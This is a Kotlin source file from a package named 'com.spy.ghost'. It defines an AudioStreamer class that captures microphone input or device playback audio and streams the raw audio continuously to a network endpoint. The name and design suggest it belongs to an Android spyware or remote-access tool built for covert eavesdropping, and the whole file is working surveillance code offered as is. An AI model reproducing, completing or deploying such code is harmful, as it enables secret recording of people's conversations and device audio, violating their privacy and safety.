package com.spy.ghost

import android.content.Context
import android.media.*
import android.media.projection.MediaProjection
import android.os.Build
import okio.ByteString
import okio.ByteString.Companion.toByteString

class AudioStreamer(
    private val ctx: Context,
    private val net: Net
) {
    var useMic = false

    private var rec: AudioRecord? = null
    private var th: Thread? = null
    @Volatile private var running = false

    fun start(mp: MediaProjection?) {
        if (running) return
        val rate = 48000
        val fmt = AudioFormat.Builder()
            .setEncoding(AudioFormat.ENCODING_PCM_16BIT)
            .setSampleRate(rate)
            .setChannelMask(AudioFormat.CHANNEL_IN_MONO)
            .build()

        val b = AudioRecord.Builder()
            .setAudioFormat(fmt)
            .setBufferSizeInBytes(16384)

        if (!useMic && mp != null && Build.VERSION.SDK_INT >= 29) {
            val cfg = AudioPlaybackCaptureConfiguration.Builder(mp)
                .addMatchingUsage(AudioAttributes.USAGE_MEDIA)
                .addMatchingUsage(AudioAttributes.USAGE_GAME)
                .addMatchingUsage(AudioAttributes.USAGE_UNKNOWN)
                .addMatchingUsage(AudioAttributes.USAGE_ASSISTANCE_NAVIGATION_GUIDANCE)
                .build()
            b.setAudioPlaybackCaptureConfig(cfg)
        } else {
            b.setAudioSource(MediaRecorder.AudioSource.MIC)
        }

        val r = try { b.build() } catch (_: Exception) { return }
        if (r.state != AudioRecord.STATE_INITIALIZED) { r.release(); return }

        rec = r
        running = true
        r.startRecording()

        th = Thread {
            val buf = ByteArray(4096)
            while (running) {
                val n = r.read(buf, 0, buf.size)
                if (n > 0) net.sendBin(HEADER + buf.copyOf(n).toByteString())
            }
        }.also { it.start() }
    }

    fun stop() {
        running = false
        try { rec?.stop() } catch (_: Exception) {}
        try { rec?.release() } catch (_: Exception) {}
        rec = null
        th = null
    }

    companion object {
        val HEADER: ByteString = byteArrayOf(2).toByteString()
    }
}
